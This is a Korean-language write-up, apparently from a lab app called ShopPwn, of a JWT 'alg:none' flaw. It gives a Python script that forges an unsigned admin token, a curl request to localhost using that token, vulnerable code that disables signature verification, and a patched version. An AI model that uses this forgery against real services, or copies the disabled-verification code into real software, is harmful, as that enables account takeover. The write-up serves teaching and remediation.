# JWT Algorithm None — ShopPwn Write-up

## 개요
- **취약점:** JWT Algorithm None Attack (CWE-347)
- **영향:** 서명 검증 없이 임의 JWT 위조, 다른 사용자 또는 관리자로 위장
- **엔드포인트:** 쿠키 `access_token`을 사용하는 모든 인증 엔드포인트 (`/orders`, `/orders/{id}` 등)

## 재현 방법

### 1단계: alg:none 위조 토큰 생성
```bash
# Header: {"alg":"none","typ":"JWT"}
# Payload: {"sub":"1","username":"admin","role":"admin"}
# Signature: (빈 문자열)

python3 - <<'EOF'
import base64, json

header = base64.urlsafe_b64encode(
    json.dumps({"alg": "none", "typ": "JWT"}).encode()
).rstrip(b'=').decode()

payload = base64.urlsafe_b64encode(
    json.dumps({"sub": "1", "username": "admin", "role": "admin"}).encode()
).rstrip(b'=').decode()

token = f"{header}.{payload}."
print(token)
EOF
```

### 2단계: 위조 토큰으로 요청
```bash
curl http://localhost:8000/orders \
  --cookie "access_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9."
# 응답: 서명 검증 없이 user_id=1의 주문 목록 반환
```

## 취약한 코드 (`app/routers/orders.py`)
```python
def get_current_user_id(request: Request) -> Optional[int]:
    from jose import jwt
    from app.config import settings
    token = request.cookies.get("access_token")
    if not token:
        return None
    try:
        payload = jwt.decode(
            token, settings.secret_key,
            algorithms=["HS256", "none"],
            options={"verify_signature": False}  # 취약: JWT alg:none 허용
        )
        return int(payload.get("sub", 0))
    except Exception:
        return None
```

## 패치 코드
```python
def get_current_user_id(request: Request) -> Optional[int]:
    from jose import jwt
    from app.config import settings
    token = request.cookies.get("access_token")
    if not token:
        return None
    try:
        payload = jwt.decode(
            token, settings.secret_key,
            algorithms=["HS256"]  # 수정: 허용 알고리즘을 HS256만으로 제한
            # options의 verify_signature 기본값은 True이므로 명시 불필요
        )
        return int(payload.get("sub", 0))
    except Exception:
        return None
```

## 원인 / 영향 / 대응
- **원인:** `algorithms` 목록에 `"none"` 포함, `verify_signature: False` 옵션으로 서명 검증 비활성화
- **영향:** 서명 없이 임의 사용자/관리자 권한으로 위조 토큰 생성 가능, 모든 인증 체계 우회
- **대응:** 허용 알고리즘을 강력한 알고리즘(HS256/RS256)만으로 제한, `verify_signature: False` 옵션 제거, 서버 시작 시 alg:none 토큰 자동 거부 확인
